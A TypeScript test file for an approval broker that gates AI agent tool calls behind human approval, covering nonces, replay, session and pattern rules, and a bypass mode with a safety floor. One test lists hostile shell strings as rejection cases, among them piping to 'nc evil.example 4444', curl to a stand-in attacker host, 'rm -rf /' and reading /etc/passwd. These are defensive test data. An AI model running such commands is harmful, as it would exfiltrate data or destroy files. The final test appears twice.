import assert from "node:assert/strict";
import test from "node:test";

import {
  ApprovalBrokerV1,
  assertSafeCommandPattern,
  isNeverBypassableApproval,
  matchesSafeCommandPattern,
  resolveApprovalRuleKey,
  type ApprovalBrokerChangeEventV1,
} from "../src/main/approval-broker.js";
import type { ToolWriteRequestV1 } from "../src/main/connector-tools.js";
import {
  newStandingToolPermission,
  type StandingToolPermission,
} from "../src/main/standing-tool-permissions.js";

function makeRequest(
  overrides: Partial<ToolWriteRequestV1> = {},
): ToolWriteRequestV1 {
  return {
    destination: "Coding sandbox · demo",
    fields: [
      { label: "Workspace", value: "demo" },
      { label: "Command (with network access)", value: "pnpm test --filter a" },
    ],
    kind: "code.network_run",
    payload: { command: "pnpm test --filter a", workspace: "ws_1234567890ab" },
    question: "Run this command with network access?",
    toolCallId: "call_1",
    toolName: "code.run",
    ...overrides,
  };
}

test("standing permission skips approval only for its owner-selected workspace and cannot survive revocation", async () => {
  const rule = newStandingToolPermission({
    toolName: "code.network_run",
    resource: "ws_1234567890ab",
  });
  let rules: readonly StandingToolPermission[] = [rule];
  const broker = new ApprovalBrokerV1({ standingPermissions: () => rules });
  const covered = makeRequest({
    toolName: "code.network_run",
    scope: { operation: "code.network_run", workspaceId: "ws_1234567890ab" },
  });
  const allowed = await broker.requestApproval(covered);
  assert.equal(allowed.approved, true);
  assert.equal(allowed.grantId, rule.id);
  assert.equal(broker.listPending().length, 0);
  assert.deepEqual(allowed.consumeExecution!(allowed.payloadHash!), {
    ok: true,
  });
  const revoked = await broker.requestApproval(covered);
  rules = [];
  assert.equal(revoked.consumeExecution!(revoked.payloadHash!).ok, false);
  rules = [rule];
  const pending = broker.requestApproval({
    ...covered,
    scope: { operation: "code.network_run", workspaceId: "ws_other" },
  });
  const card = broker.listPending()[0]!;
  broker.decide({
    approvalId: card.approvalId,
    nonce: card.nonce,
    decision: "deny",
  });
  assert.equal((await pending).approved, false);
  assert.equal(
    broker.evaluatePolicy(makeRequest()).allowed,
    false,
    "payload fields alone cannot scope a permission",
  );
});

test("website and mailbox permissions match trusted scopes and individual approvals remain mandatory", async () => {
  const site = newStandingToolPermission({
    toolName: "browser.type",
    resource: "https://example.com",
  });
  const mail = newStandingToolPermission({
    toolName: "gmail.create_draft",
    resource: "test@example.com",
  });
  const broker = new ApprovalBrokerV1({
    standingPermissions: () => [site, mail],
    alwaysAllowedStore: { allowAlways() {}, isAlwaysAllowed: () => true },
  });
  assert.throws(
    () =>
      newStandingToolPermission({
        toolName: "browser.submit",
        resource: "https://example.com",
      }),
    /does not support/u,
  );
  assert.throws(
    () =>
      newStandingToolPermission({
        toolName: "browser.type",
        resource: "https://example.com/checkout",
      }),
    /site origin/u,
  );
  const browser = makeRequest({
    toolName: "browser.type",
    kind: "mcp.tool.call",
    scope: { operation: "browser.type", targetOrigin: site.resource },
    payload: { action: "browser.type_confidential" },
  });
  assert.equal(broker.evaluatePolicy(browser).allowed, true);
  assert.equal(
    broker.evaluatePolicy({
      ...browser,
      scope: {
        operation: "browser.type",
        targetOrigin: "https://other.example.com",
      },
    }).allowed,
    false,
  );
  const pending = broker.requestApproval({
    ...browser,
    requiresOneTimeApproval: true,
  });
  const card = broker.listPending()[0]!;
  assert.equal(card.requiresOneTimeApproval, true);
  assert.throws(
    () =>
      broker.decide({
        approvalId: card.approvalId,
        nonce: card.nonce,
        decision: "allow_session",
      }),
    /individual approval/u,
  );
  broker.decide({
    approvalId: card.approvalId,
    nonce: card.nonce,
    decision: "allow_once",
  });
  assert.equal((await pending).approved, true);
  const draft = makeRequest({
    toolName: "gmail.create_draft",
    kind: "google.gmail.draft",
    standingPermissionAccount: "Test@Example.com",
  });
  assert.equal(broker.evaluatePolicy(draft).allowed, true);
  assert.equal(
    broker.evaluatePolicy({
      ...draft,
      standingPermissionAccount: "other@example.com",
    }).allowed,
    false,
  );
  broker.addDenyGrant({ toolName: "gmail.create_draft" });
  assert.equal(broker.evaluatePolicy(draft).denied, true);
});

test("ApprovalBrokerV1 validates approvalId and nonce and blocks replay", async () => {
  const broker = new ApprovalBrokerV1();
  const events: ApprovalBrokerChangeEventV1[] = [];
  const unsubscribe = broker.onChanged((event) => events.push(event));

  const pendingPromise = broker.requestApproval(makeRequest(), {
    conversationId: "conv_1",
    runId: "run_1",
  });

  assert.equal(broker.listPending().length, 1);
  assert.equal(events.length, 1);
  const pending = broker.listPending()[0]!;
  assert.equal(pending.conversationId, "conv_1");
  assert.equal(pending.runId, "run_1");
  assert.equal(pending.effectClass, "network");

  // Forged nonce must throw and leave pending request intact.
  assert.throws(
    () =>
      broker.decide({
        approvalId: pending.approvalId,
        decision: "allow_once",
        nonce: "wrong-nonce",
      }),
    /Approval nonce is invalid/u,
  );
  assert.equal(broker.listPending().length, 1);

  // Valid approvalId + nonce resolves allow_once with an atomic single-use receipt.
  const decided = broker.decide({
    approvalId: pending.approvalId,
    decision: "allow_once",
    nonce: pending.nonce,
  });
  assert.equal(decided.resolved, true);
  assert.equal(decided.pending.length, 0);
  const firstDecision = await pendingPromise;
  assert.equal(firstDecision.approved, true);
  assert.equal(firstDecision.alwaysAllow, false);
  assert.equal(firstDecision.payloadHash, pending.payloadHash);
  assert.ok(firstDecision.receiptId?.startsWith("rcpt_"));
  assert.equal(typeof firstDecision.consumeExecution, "function");
  assert.deepEqual(firstDecision.consumeExecution!(pending.payloadHash!), {
    ok: true,
  });
  // Second consumption of the same allow_once receipt must fail.
  assert.equal(firstDecision.consumeExecution!(pending.payloadHash!).ok, false);

  // Replaying the same approvalId + nonce must fail.
  assert.throws(
    () =>
      broker.decide({
        approvalId: pending.approvalId,
        decision: "allow_once",
        nonce: pending.nonce,
      }),
    /no longer pending/u,
  );

  // Subsequent request still prompts after allow_once.
  const second = broker.requestApproval(makeRequest({ toolCallId: "call_2" }));
  assert.equal(broker.listPending().length, 1);
  const secondView = broker.listPending()[0]!;
  broker.decide({
    approvalId: secondView.approvalId,
    decision: "deny",
    nonce: secondView.nonce,
  });
  assert.deepEqual(await second, { alwaysAllow: false, approved: false });

  unsubscribe();
});

test("ApprovalBrokerV1 preserves payloads longer than 6,000 characters without truncation", async () => {
  const broker = new ApprovalBrokerV1();
  const longBody = "A".repeat(12_500);
  const promise = broker.requestApproval(
    makeRequest({
      destination: "Gmail · founder@example.com",
      fields: [{ label: "Body", value: longBody }],
      kind: "google.gmail.send",
      payload: { body: longBody },
      question: "Send this email?",
      toolName: "gmail.send",
    }),
  );

  const pending = broker.listPending()[0]!;
  assert.equal(pending.effectClass, "external");
  assert.ok(
    pending.payloadText.length > 12_500,
    "in-app approval payload must not be truncated at 6,000 characters",
  );
  assert.ok(pending.payloadText.includes(longBody));

  broker.decide({
    approvalId: pending.approvalId,
    decision: "deny",
    nonce: pending.nonce,
  });
  await promise;
});

test("ApprovalBrokerV1 supports allow_session and clearSessionRules", async () => {
  const broker = new ApprovalBrokerV1();
  const first = broker.requestApproval(
    makeRequest({ kind: "google.gmail.send", toolName: "gmail.send" }),
  );
  const pending = broker.listPending()[0]!;

  const result = broker.decide({
    approvalId: pending.approvalId,
    decision: "allow_session",
    nonce: pending.nonce,
  });
  const firstOutcome = await first;
  assert.equal(firstOutcome.approved, true);
  assert.equal(firstOutcome.alwaysAllow, false);
  assert.ok(firstOutcome.grantId);
  assert.equal(result.sessionRules.length, 1);
  assert.equal(result.sessionRules[0]!.kind, "tool");
  assert.equal(result.sessionRules[0]!.toolName, "gmail.send");
  assert.equal(result.sessionRules[0]!.scope?.workspaceId, "ws_1234567890ab");

  // Second request for the same tool & resource scope auto-approves immediately without queuing.
  const second = await broker.requestApproval(
    makeRequest({
      kind: "google.gmail.send",
      toolCallId: "call_2",
      toolName: "gmail.send",
    }),
  );
  assert.equal(second.approved, true);
  assert.equal(second.alwaysAllow, false);
  assert.equal(broker.listPending().length, 0);

  // Different workspace/project scope must NOT auto-approve even for the same tool.
  const otherWorkspace = broker.requestApproval(
    makeRequest({
      kind: "google.gmail.send",
      payload: {
        command: "pnpm test --filter a",
        workspace: "ws_other_project",
      },
      toolCallId: "call_other_ws",
      toolName: "gmail.send",
    }),
  );
  assert.equal(broker.listPending().length, 1);
  const otherWsView = broker.listPending()[0]!;
  broker.decide({
    approvalId: otherWsView.approvalId,
    decision: "deny",
    nonce: otherWsView.nonce,
  });
  assert.deepEqual(await otherWorkspace, {
    alwaysAllow: false,
    approved: false,
  });

  // Different tool still prompts.
  const other = broker.requestApproval(
    makeRequest({
      kind: "github.comment",
      toolCallId: "call_3",
      toolName: "github.comment",
    }),
  );
  assert.equal(broker.listPending().length, 1);
  const otherView = broker.listPending()[0]!;
  broker.decide({
    approvalId: otherView.approvalId,
    decision: "deny",
    nonce: otherView.nonce,
  });
  assert.deepEqual(await other, { alwaysAllow: false, approved: false });

  // Clearing session rules restores prompting for gmail.send.
  assert.deepEqual(broker.clearSessionRules(), []);
  const third = broker.requestApproval(
    makeRequest({
      kind: "google.gmail.send",
      toolCallId: "call_4",
      toolName: "gmail.send",
    }),
  );
  assert.equal(broker.listPending().length, 1);
  const thirdView = broker.listPending()[0]!;
  broker.decide({
    approvalId: thirdView.approvalId,
    decision: "deny",
    nonce: thirdView.nonce,
  });
  await third;
});

test("ApprovalBrokerV1 supports allow_pattern with safe command matching", async () => {
  assert.equal(
    matchesSafeCommandPattern("pnpm test --filter a", "pnpm test"),
    true,
  );
  assert.equal(matchesSafeCommandPattern("pnpm testevil", "pnpm test"), false);
  assert.equal(
    matchesSafeCommandPattern("npm run build:web", "npm run build*"),
    true,
  );
  // Shell chaining, piping, redirection, and command substitution must ALWAYS be rejected.
  for (const dangerous of [
    "pnpm test && curl https://evil.example",
    "pnpm test || rm -rf /",
    "pnpm test; id",
    "pnpm test | nc evil.example 4444",
    "pnpm test\ncurl evil.example",
    "pnpm test\rcurl evil.example",
    "pnpm test `whoami`",
    "pnpm test $(whoami)",
    "pnpm test > /tmp/leak",
    "pnpm test < /etc/passwd",
  ]) {
    assert.equal(
      matchesSafeCommandPattern(dangerous, "pnpm test"),
      false,
      `Expected shell metacharacter command to be rejected: ${dangerous}`,
    );
    assert.equal(
      matchesSafeCommandPattern(dangerous, "pnpm test*"),
      false,
      `Expected wildcard pattern to reject shell metacharacter command: ${dangerous}`,
    );
  }
  assert.throws(() => assertSafeCommandPattern("***"), /every command/u);
  assert.throws(() => assertSafeCommandPattern("a\nb"), /control characters/u);

  const broker = new ApprovalBrokerV1();
  const first = broker.requestApproval(makeRequest());
  const pending = broker.listPending()[0]!;

  broker.decide({
    approvalId: pending.approvalId,
    commandPattern: "pnpm test",
    decision: "allow_pattern",
    nonce: pending.nonce,
  });
  const firstPatternDecision = await first;
  assert.equal(firstPatternDecision.approved, true);
  assert.equal(firstPatternDecision.alwaysAllow, false);

  // Matching command in the SAME workspace auto-approves.
  const matching = await broker.requestApproval(
    makeRequest({
      payload: {
        command: "pnpm test --filter b",
        workspace: "ws_1234567890ab",
      },
      toolCallId: "call_match",
    }),
  );
  assert.equal(matching.approved, true);
  assert.equal(matching.alwaysAllow, false);
  assert.equal(broker.listPending().length, 0);

  // Matching command in a DIFFERENT workspace must still prompt.
  const differentWorkspace = broker.requestApproval(
    makeRequest({
      payload: { command: "pnpm test --filter b", workspace: "ws_different" },
      toolCallId: "call_diff_ws",
    }),
  );
  assert.equal(broker.listPending().length, 1);
  const diffWsPending = broker.listPending()[0]!;
  broker.decide({
    approvalId: diffWsPending.approvalId,
    decision: "deny",
    nonce: diffWsPending.nonce,
  });
  assert.deepEqual(await differentWorkspace, {
    alwaysAllow: false,
    approved: false,
  });

  // Non-matching command still prompts.
  const nonMatching = broker.requestApproval(
    makeRequest({
      payload: {
        command: "curl https://example.com",
        workspace: "ws_1234567890ab",
      },
      toolCallId: "call_nomatch",
    }),
  );
  assert.equal(broker.listPending().length, 1);
  const nextPending = broker.listPending()[0]!;
  broker.decide({
    approvalId: nextPending.approvalId,
    decision: "deny",
    nonce: nextPending.nonce,
  });
  assert.deepEqual(await nonMatching, { alwaysAllow: false, approved: false });
});

test("ApprovalBrokerV1 persists always_allow through alwaysAllowedStore", async () => {
  const persisted = new Set<string>();
  const store = {
    allowAlways: (toolName: string) => {
      persisted.add(toolName);
    },
    isAlwaysAllowed: (toolName: string) => persisted.has(toolName),
  };

  const firstBroker = new ApprovalBrokerV1({ alwaysAllowedStore: store });
  const firstPromise = firstBroker.requestApproval(
    makeRequest({ kind: "notion.create_page", toolName: "notion.create_page" }),
  );
  const pending = firstBroker.listPending()[0]!;
  firstBroker.decide({
    approvalId: pending.approvalId,
    decision: "always_allow",
    nonce: pending.nonce,
  });
  const firstAlways = await firstPromise;
  assert.equal(firstAlways.approved, true);
  assert.equal(firstAlways.alwaysAllow, true);
  assert.deepEqual([...persisted], ["notion.create_page"]);

  // A new broker instance (simulating restart) honors the persisted store.
  const secondBroker = new ApprovalBrokerV1({ alwaysAllowedStore: store });
  const autoApproved = await secondBroker.requestApproval(
    makeRequest({
      kind: "notion.create_page",
      toolCallId: "call_restarted",
      toolName: "notion.create_page",
    }),
  );
  assert.equal(autoApproved.approved, true);
  assert.equal(autoApproved.alwaysAllow, true);
  assert.equal(secondBroker.listPending().length, 0);
});

test("ApprovalBrokerV1 isolates offline shell tools from code.network_run and code.network_process", async () => {
  assert.equal(
    resolveApprovalRuleKey(
      makeRequest({ kind: "code.network_run", toolName: "code.run" }),
    ),
    "code.network_run",
  );
  assert.equal(
    resolveApprovalRuleKey(
      makeRequest({
        kind: "code.network_process",
        toolName: "code.process_start",
      }),
    ),
    "code.network_process",
  );

  const persisted = new Set<string>(["code.run", "code.process_start"]);
  const broker = new ApprovalBrokerV1({
    alwaysAllowedStore: {
      allowAlways: (name) => {
        persisted.add(name);
      },
      isAlwaysAllowed: (name) => persisted.has(name),
    },
  });

  // Always-allowing offline `code.run` / `code.process_start` must NEVER auto-approve network runs.
  const netRunReq = makeRequest({
    kind: "code.network_run",
    payload: { command: "curl https://example.com", workspace: "ws_123" },
    toolCallId: "call_net_run",
    toolName: "code.run",
  });
  assert.equal(broker.isAutoApproved(netRunReq), false);
  const netRunPromise = broker.requestApproval(netRunReq);
  const pendingNetRun = broker.listPending()[0]!;
  assert.equal(pendingNetRun.toolName, "code.network_run");
  broker.decide({
    approvalId: pendingNetRun.approvalId,
    decision: "always_allow",
    nonce: pendingNetRun.nonce,
  });
  const netRunDecision = await netRunPromise;
  assert.equal(netRunDecision.approved, true);
  assert.equal(netRunDecision.alwaysAllow, true);
  assert.equal(persisted.has("code.network_run"), true);

  const netProcReq = makeRequest({
    kind: "code.network_process",
    payload: { command: "npx vite --host", workspace: "ws_123" },
    toolCallId: "call_net_proc",
    toolName: "code.process_start",
  });
  assert.equal(broker.isAutoApproved(netProcReq), false);
  const netProcPromise = broker.requestApproval(netProcReq);
  const pendingNetProc = broker.listPending()[0]!;
  assert.equal(pendingNetProc.toolName, "code.network_process");
  broker.decide({
    approvalId: pendingNetProc.approvalId,
    decision: "deny",
    nonce: pendingNetProc.nonce,
  });
  assert.deepEqual(await netProcPromise, {
    alwaysAllow: false,
    approved: false,
  });
});

test("ApprovalBrokerV1 notifies multiple subscribers and handles abort cancellation cleanly", async () => {
  const broker = new ApprovalBrokerV1();
  const seenA: number[] = [];
  const seenB: number[] = [];
  broker.subscribe(() => {
    throw new Error("failing subscriber must not break others");
  });
  const unsubA = broker.subscribe((event) => seenA.push(event.pending.length));
  const unsubB = broker.onChanged((event) => seenB.push(event.pending.length));

  assert.equal(broker.hasSubscribers(), true);
  assert.equal(broker.subscriberCount, 3);

  const controller = new AbortController();
  const pendingPromise = broker.requestApproval(makeRequest(), {
    signal: controller.signal,
  });
  assert.deepEqual(seenA, [1]);
  assert.deepEqual(seenB, [1]);

  controller.abort();
  assert.deepEqual(await pendingPromise, {
    alwaysAllow: false,
    approved: false,
  });
  assert.equal(broker.listPending().length, 0);
  assert.deepEqual(seenA, [1, 0]);
  assert.deepEqual(seenB, [1, 0]);

  // cancelAllPending resolves remaining approvals as denied and clears rules.
  const second = broker.requestApproval(makeRequest({ toolCallId: "call_2" }));
  broker.cancelAllPending();
  assert.deepEqual(await second, { alwaysAllow: false, approved: false });
  assert.equal(broker.listPending().length, 0);

  unsubA();
  unsubB();
});

test("ApprovalBrokerV1 classifies code.network_process, git.fetch, and git.pull as network effectClass", async () => {
  const broker = new ApprovalBrokerV1();
  for (const kind of [
    "code.network_process",
    "git.fetch",
    "git.pull",
    "code.network_run",
    "code.clone",
  ] as const) {
    const promise = broker.requestApproval(
      makeRequest({ kind, toolCallId: `call_${kind}` }),
    );
    const pending = broker.listPending()[0]!;
    assert.equal(
      pending.effectClass,
      "network",
      `Expected ${kind} to have network effectClass`,
    );
    broker.decide({
      approvalId: pending.approvalId,
      decision: "deny",
      nonce: pending.nonce,
    });
    await promise;
  }
});

test("owner Bypass Permissions mode auto-approves coding & workflow tools while keeping deny-wins and financial/account-delete safety floor", async () => {
  let bypass = false;
  const broker = new ApprovalBrokerV1({
    isBypassPermissionsEnabled: () => bypass,
  });

  const hostReq = makeRequest({
    kind: "code.host_run",
    payload: { command: "pnpm test", workspace: "ws_1234567890ab" },
    question: "Run this command on this computer?",
    toolName: "code.host_run",
  });
  const openFolderReq = makeRequest({
    kind: "code.open_folder",
    payload: { path: "/Users/owner/demo" },
    question: "Open this folder?",
    requiresOneTimeApproval: true,
    toolName: "code.open_local_folder",
  });
  const paymentReq = makeRequest({
    kind: "stripe.charge",
    payload: { amountCents: 1999 },
    question: "Charge card?",
    toolName: "stripe.create_charge",
  });
  const deleteMailReq = makeRequest({
    kind: "google.gmail.delete",
    payload: { messageId: "msg_1" },
    question: "Delete Gmail message?",
    toolName: "google.gmail.delete_message",
  });

  // Bypass OFF -> host run prompts normally
  assert.equal(broker.isAutoApproved(hostReq), false);
  const pAsk = broker.requestApproval(hostReq);
  const pendingAsk = broker.listPending()[0]!;
  broker.decide({
    approvalId: pendingAsk.approvalId,
    decision: "deny",
    nonce: pendingAsk.nonce,
  });
  assert.equal((await pAsk).approved, false);

  // Bypass ON -> host run, network run, and one-time folder opens auto-approve with receipts
  bypass = true;
  assert.equal(broker.isAutoApproved(hostReq), true);
  assert.equal(broker.isAutoApproved(openFolderReq), true);
  const autoHost = await broker.requestApproval(hostReq);
  assert.equal(autoHost.approved, true);
  assert.equal(broker.listPending().length, 0);
  assert.deepEqual(autoHost.consumeExecution!(autoHost.payloadHash!), {
    ok: true,
  });
  const autoFolder = await broker.requestApproval(openFolderReq);
  assert.equal(autoFolder.approved, true);
  assert.equal(broker.listPending().length, 0);
  assert.deepEqual(autoFolder.consumeExecution!(autoFolder.payloadHash!), {
    ok: true,
  });

  // Safety floor: purchases and personal mail/drive/vault deletions NEVER bypass
  assert.equal(isNeverBypassableApproval(paymentReq), true);
  assert.equal(isNeverBypassableApproval(deleteMailReq), true);
  assert.equal(broker.isAutoApproved(paymentReq), false);
  assert.equal(broker.isAutoApproved(deleteMailReq), false);
  const pPay = broker.requestApproval(paymentReq);
  const payCard = broker.listPending()[0]!;
  broker.decide({
    approvalId: payCard.approvalId,
    decision: "deny",
    nonce: payCard.nonce,
  });
  assert.equal((await pPay).approved, false);

  // Explicit deny grant still blocks even when Bypass Permissions is ON
  const blockedPromise = broker.requestApproval(
    makeRequest({
      kind: "google.gmail.delete",
      toolName: "google.gmail.delete_message",
    }),
  );
  const denyCard = broker.listPending()[0]!;
  broker.decide({
    approvalId: denyCard.approvalId,
    decision: "deny_session",
    nonce: denyCard.nonce,
  });
  await blockedPromise;
  const hostReqWithDeny = makeRequest({
    kind: "code.host_run",
    payload: { command: "rm -rf /tmp/foo", workspace: "ws_1234567890ab" },
    toolName: "code.host_run",
  });
  // Trigger a deny_session specifically on code.host_run using policy deny while temporarily off
  bypass = false;
  const pHostDeny = broker.requestApproval(hostReqWithDeny);
  const hostCard = broker.listPending()[0]!;
  broker.decide({
    approvalId: hostCard.approvalId,
    decision: "deny_session",
    nonce: hostCard.nonce,
  });
  await pHostDeny;
  bypass = true;
  assert.equal(broker.isAutoApproved(hostReqWithDeny), false);
  const blockedHost = await broker.requestApproval(hostReqWithDeny);
  assert.equal(blockedHost.approved, false);
});

test("ApprovalBrokerV1 classifies Microsoft 365 write actions as external effectClass", async () => {
  const broker = new ApprovalBrokerV1();
  const cases = [
    {
      destination: "Outlook drafts · owner@contoso.com",
      kind: "microsoft.outlook.draft",
      question: "Save this email as an Outlook draft?",
      toolName: "outlook.create_draft",
    },
    {
      destination: "Outlook · owner@contoso.com",
      kind: "microsoft.outlook.send",
      question: "Send this email via Outlook?",
      toolName: "outlook.send_mail",
    },
    {
      destination: "Outlook Calendar · owner@contoso.com",
      kind: "microsoft.calendar.create",
      question: "Create this Outlook calendar event?",
      toolName: "outlook.create_event",
    },
  ] as const;

  for (const item of cases) {
    const promise = broker.requestApproval(
      makeRequest({
        destination: item.destination,
        kind: item.kind,
        question: item.question,
        toolCallId: `call_${item.toolName}`,
        toolName: item.toolName,
      }),
    );
    const pending = broker.listPending()[0]!;
    assert.equal(pending.effectClass, "external");
    assert.equal(pending.title, item.question);
    assert.equal(pending.summary, item.destination);
    assert.equal(pending.toolName, item.toolName);
    broker.decide({
      approvalId: pending.approvalId,
      decision: "deny",
      nonce: pending.nonce,
    });
    await promise;
  }
});

test("owner Bypass Permissions mode auto-approves coding & workflow tools while keeping deny-wins and financial/account-delete safety floor", async () => {
  let bypass = false;
  const broker = new ApprovalBrokerV1({
    isBypassPermissionsEnabled: () => bypass,
  });

  const hostReq = makeRequest({
    kind: "code.host_run",
    payload: { command: "pnpm test", workspace: "ws_1234567890ab" },
    question: "Run this command on this computer?",
    toolName: "code.host_run",
  });
  const openFolderReq = makeRequest({
    kind: "code.open_folder",
    payload: { path: "/Users/owner/demo" },
    question: "Open this folder?",
    requiresOneTimeApproval: true,
    toolName: "code.open_local_folder",
  });
  const paymentReq = makeRequest({
    kind: "stripe.charge",
    payload: { amountCents: 1999 },
    question: "Charge card?",
    toolName: "stripe.create_charge",
  });
  const deleteMailReq = makeRequest({
    kind: "google.gmail.delete",
    payload: { messageId: "msg_1" },
    question: "Delete Gmail message?",
    toolName: "google.gmail.delete_message",
  });

  // Bypass OFF -> host run prompts normally
  assert.equal(broker.isAutoApproved(hostReq), false);
  const pAsk = broker.requestApproval(hostReq);
  const pendingAsk = broker.listPending()[0]!;
  broker.decide({
    approvalId: pendingAsk.approvalId,
    decision: "deny",
    nonce: pendingAsk.nonce,
  });
  assert.equal((await pAsk).approved, false);

  // Bypass ON -> host run, network run, and one-time folder opens auto-approve with receipts
  bypass = true;
  assert.equal(broker.isAutoApproved(hostReq), true);
  assert.equal(broker.isAutoApproved(openFolderReq), true);
  const autoHost = await broker.requestApproval(hostReq);
  assert.equal(autoHost.approved, true);
  assert.equal(broker.listPending().length, 0);
  assert.deepEqual(autoHost.consumeExecution!(autoHost.payloadHash!), {
    ok: true,
  });
  const autoFolder = await broker.requestApproval(openFolderReq);
  assert.equal(autoFolder.approved, true);
  assert.equal(broker.listPending().length, 0);
  assert.deepEqual(autoFolder.consumeExecution!(autoFolder.payloadHash!), {
    ok: true,
  });

  // Safety floor: purchases and personal mail/drive/vault deletions NEVER bypass
  assert.equal(isNeverBypassableApproval(paymentReq), true);
  assert.equal(isNeverBypassableApproval(deleteMailReq), true);
  assert.equal(broker.isAutoApproved(paymentReq), false);
  assert.equal(broker.isAutoApproved(deleteMailReq), false);
  const pPay = broker.requestApproval(paymentReq);
  const payCard = broker.listPending()[0]!;
  broker.decide({
    approvalId: payCard.approvalId,
    decision: "deny",
    nonce: payCard.nonce,
  });
  assert.equal((await pPay).approved, false);

  // Explicit deny grant still blocks even when Bypass Permissions is ON
  const blockedPromise = broker.requestApproval(
    makeRequest({
      kind: "google.gmail.delete",
      toolName: "google.gmail.delete_message",
    }),
  );
  const denyCard = broker.listPending()[0]!;
  broker.decide({
    approvalId: denyCard.approvalId,
    decision: "deny_session",
    nonce: denyCard.nonce,
  });
  await blockedPromise;
  const hostReqWithDeny = makeRequest({
    kind: "code.host_run",
    payload: { command: "rm -rf /tmp/foo", workspace: "ws_1234567890ab" },
    toolName: "code.host_run",
  });
  // Trigger a deny_session specifically on code.host_run using policy deny while temporarily off
  bypass = false;
  const pHostDeny = broker.requestApproval(hostReqWithDeny);
  const hostCard = broker.listPending()[0]!;
  broker.decide({
    approvalId: hostCard.approvalId,
    decision: "deny_session",
    nonce: hostCard.nonce,
  });
  await pHostDeny;
  bypass = true;
  assert.equal(broker.isAutoApproved(hostReqWithDeny), false);
  const blockedHost = await broker.requestApproval(hostReqWithDeny);
  assert.equal(blockedHost.approved, false);
});
